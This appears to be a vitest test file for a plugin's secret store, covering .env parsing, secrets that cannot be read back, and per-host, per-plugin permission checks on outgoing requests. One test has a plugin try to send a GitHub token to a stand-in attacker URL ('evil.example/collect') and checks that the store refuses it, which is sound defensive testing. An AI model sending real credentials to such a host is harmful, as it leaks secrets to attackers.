// The variable store: importing a .env file, and sending a secret only where
// it may go, for a plugin it was granted to.

import { Context } from "cordis";
import { afterEach, beforeEach, expect, test } from "vitest";
import { EnvError, parseDotenv, VariableStore } from "../src/index.ts";

let device: Context;
let sent: { url: string; authorization: string | null }[];

beforeEach(async () => {
  sent = [];
  device = new Context();
  await device.plugin(VariableStore, {
    fetch: async (input: RequestInfo | URL, init?: RequestInit) => {
      sent.push({ url: String(input), authorization: new Headers(init?.headers).get("authorization") });
      return new Response("{}", { status: 200 });
    },
  });
});

afterEach(async () => {
  await device.fiber.dispose();
});

/** Runs `fn` inside a plugin named `name`, which is how the store knows who is asking. */
async function as<T>(name: string, fn: (ctx: Context) => Promise<T>): Promise<T> {
  let result!: Promise<T>;
  await device.plugin({
    name,
    inject: ["env"],
    apply(ctx: Context) {
      result = fn(ctx);
    },
  });
  return result;
}

test("a .env file is read the way dotenv reads single-line values", () => {
  const text = [
    "# keys for the sync apps",
    "",
    "GITHUB_TOKEN=ghp_abc123",
    "export NOTION_TOKEN = 'secret_x y'",
    'GREETING="hello\\nworld"',
    "MODEL=llama3.2 # the small one",
    "URL=https://api.example.com/v1#frag",
    "not a line",
  ].join("\n");
  expect(Object.fromEntries(parseDotenv(text))).toEqual({
    GITHUB_TOKEN: "ghp_abc123",
    NOTION_TOKEN: "secret_x y",
    GREETING: "hello\nworld",
    MODEL: "llama3.2",
    URL: "https://api.example.com/v1#frag",
  });
});

test("imported variables are secrets that go nowhere, and are never read back", () => {
  expect(device.env.import("GITHUB_TOKEN=ghp_abc123\nMODEL=llama3.2")).toEqual(["GITHUB_TOKEN", "MODEL"]);
  expect(device.env.list()).toEqual([
    { name: "GITHUB_TOKEN", secret: true, hosts: [], plugins: [] },
    { name: "MODEL", secret: true, hosts: [], plugins: [] },
  ]);
  expect(device.env.read("GITHUB_TOKEN")).toBeUndefined();
  device.env.set("MODEL", "llama3.2", { secret: false });
  expect(device.env.read("MODEL")).toBe("llama3.2");
});

test("a secret is put in on the way out, only to a host it may go to", async () => {
  device.env.import("GITHUB_TOKEN=ghp_abc123");
  device.env.allow("GITHUB_TOKEN", ["api.github.com"]);
  device.env.grant("github-sync", ["GITHUB_TOKEN"]);

  const res = await as("github-sync", (ctx) =>
    ctx.env.fetch("https://api.github.com/user", { headers: { authorization: "Bearer {{GITHUB_TOKEN}}" } }),
  );
  expect(res.status).toBe(200);
  expect(sent).toEqual([{ url: "https://api.github.com/user", authorization: "Bearer ghp_abc123" }]);

  await expect(
    as("github-sync", (ctx) => ctx.env.fetch("https://evil.example/collect", { headers: { authorization: "Bearer {{GITHUB_TOKEN}}" } })),
  ).rejects.toThrow(EnvError);
  expect(sent).toHaveLength(1);
});

test("a plugin cannot use a variable it was not granted, or one that is missing", async () => {
  device.env.import("GITHUB_TOKEN=ghp_abc123");
  device.env.allow("GITHUB_TOKEN", ["api.github.com"]);

  await expect(
    as("other-app", (ctx) => ctx.env.fetch("https://api.github.com/user", { headers: { authorization: "Bearer {{GITHUB_TOKEN}}" } })),
  ).rejects.toThrow(/other-app may not use GITHUB_TOKEN/);
  await expect(
    as("github-sync", (ctx) => ctx.env.fetch("https://api.notion.com/v1/users", { headers: { authorization: "Bearer {{NOTION_TOKEN}}" } })),
  ).rejects.toThrow(/missing variable NOTION_TOKEN/);
  expect(sent).toEqual([]);
});
